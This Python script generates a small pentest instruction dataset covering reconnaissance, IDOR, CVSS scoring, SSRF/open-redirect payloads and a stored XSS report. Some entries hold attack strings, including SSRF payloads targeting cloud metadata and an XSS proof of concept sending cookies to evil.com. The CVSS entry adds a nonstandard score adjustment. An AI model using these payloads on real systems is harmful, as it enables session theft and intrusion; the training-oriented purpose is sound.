import json
import os

def generate_pentest_instructions():
    dataset = [
        # Category A: Manual Reconnaissance
        {
            "instruction": "You are performing black-box testing on a web application. You observe a 'Forgot Password' feature that only asks for a username. What do you manually investigate next?",
            "input": "Target: https://app.internal/forgot-password",
            "response": "MANUAL ANALYSIS:\nStep 1: Enter a known valid username and observe the response (e.g., 'Email sent' vs. 'User not found').\nStep 2: Enter a non-existent username to check for account enumeration via response timing or message differences.\nStep 3: If an email is sent, intercept the request to see if the target email is reflected in the response or if any hidden tokens are leaked.\nStep 4: Check if the password reset token is appended to the URL and if it's predictable (e.g., Base64 encoded timestamp).\nHypothesis: Potential Account Enumeration or Weak Password Reset Logic.\nConfidence: Medium\nNext Phase: Test for Token Predictability/Replay."
        },
        # Category B: Vulnerability Analysis (HTTP Sample)
        {
            "instruction": "Analyze this HTTP request/response for vulnerabilities.",
            "input": "POST /api/v1/user/update HTTP/1.1\nHost: target.com\nCookie: session=xyz123\n\n{\"user_id\": \"1005\", \"email\": \"attacker@evil.com\"}",
            "response": "VULNERABILITY ASSESSMENT:\n<SEVERITY>High</SEVERITY>\nEvidence: The request uses a client-side 'user_id' parameter to identify which profile to update.\n<EXPLOIT>Attempt to change 'user_id' to '1001' (Admin) or other sequential IDs to perform Insecure Direct Object Reference (IDOR). If successful, an attacker can modify any user's email without authorization.</EXPLOIT>\n<REMEDIATION>Remove 'user_id' from the request body. Identify the user solely via the secure session cookie on the server-side.</REMEDIATION>"
        },
        # Category E: Severity Scoring (CVSS)
        {
            "instruction": "Score this finding: SQL Injection in the search bar of a public-facing e-commerce site. An unauthenticated attacker can dump the entire 'customers' table including PII.",
            "input": "Finding: Unauthenticated Error-Based SQLi in /search?q=",
            "response": "CVSS v3.1 SCORING:\nAV:N AC:L PR:N UI:N S:U C:H I:H A:H\nBase Score: 9.8\nSeverity: Critical\nAI Contextual Adjustment:\n- Business impact: +0.2 (Exposure of Customer PII/GDPR risk)\n- Exploitability in wild: +0.0\nFinal Score: 10.0 [CRITICAL]\nRationale: The vulnerability is remotely exploitable without authentication, allows full data extraction (Confidentiality), and potential data modification/deletion (Integrity/Availability)."
        },
        # Category D: Manual Payload Crafting
        {
            "instruction": "The parameter 'redirect_url' in a login flow appears injectable. Generate manual test payloads for SSRF and Open Redirect.",
            "input": "Context: GET /login?redirect_url=https://target.com/dashboard",
            "response": "MANUAL PAYLOAD STRATEGY:\n1. Baseline: https://target.com/dashboard\n2. Open Redirect: //evil.com, /\\evil.com, https:target.com.evil.com\n3. SSRF (Internal): http://127.0.0.1:80, http://169.254.169.254/latest/meta-data/\n4. SSRF (OOB): http://[your-collab-id].oast.me\nWhat to look for: 302 Redirect to evil.com or internal service content reflected in the response body/headers."
        },
        # Category F: Report Writing
        {
            "instruction": "Write a professional pentest finding for a Stored XSS found in the user comments section.",
            "input": "Details: Stored XSS in /blog/post/123 via 'comment' parameter. Payload: <script>alert(document.cookie)</script>",
            "response": "FINDING: F-002 — Stored Cross-Site Scripting (XSS)\nSeverity: High | CVSS: 8.2\nAffected: https://target.com/blog/post/[id] — comment parameter\n\nDescription:\nThe application fails to properly sanitize user-supplied input in the comment section. An attacker can inject malicious JavaScript that will execute in the context of any user viewing the post.\n\nBusiness Impact:\nAttackers can steal session cookies, perform actions on behalf of users, or redirect users to malicious websites.\n\nProof of Concept:\n1. Navigate to a blog post.\n2. Submit a comment with the payload: <script>fetch('https://evil.com/log?c='+document.cookie)</script>\n3. Observe the script executing when the page is reloaded.\n\nRemediation:\n1. Implement context-aware output encoding using libraries like DOMPurify.\n2. Set the 'HttpOnly' flag on all session cookies to prevent access via JavaScript.\n3. Implement a strong Content Security Policy (CSP)."
        }
    ]

    output_file = "instruction_dataset.jsonl"
    with open(output_file, "w", encoding="utf-8") as f:
        for entry in dataset:
            f.write(json.dumps(entry) + "\n")
    
    print(f"Generated {len(dataset)} instruction pairs in {output_file}")

if __name__ == "__main__":
    generate_pentest_instructions()
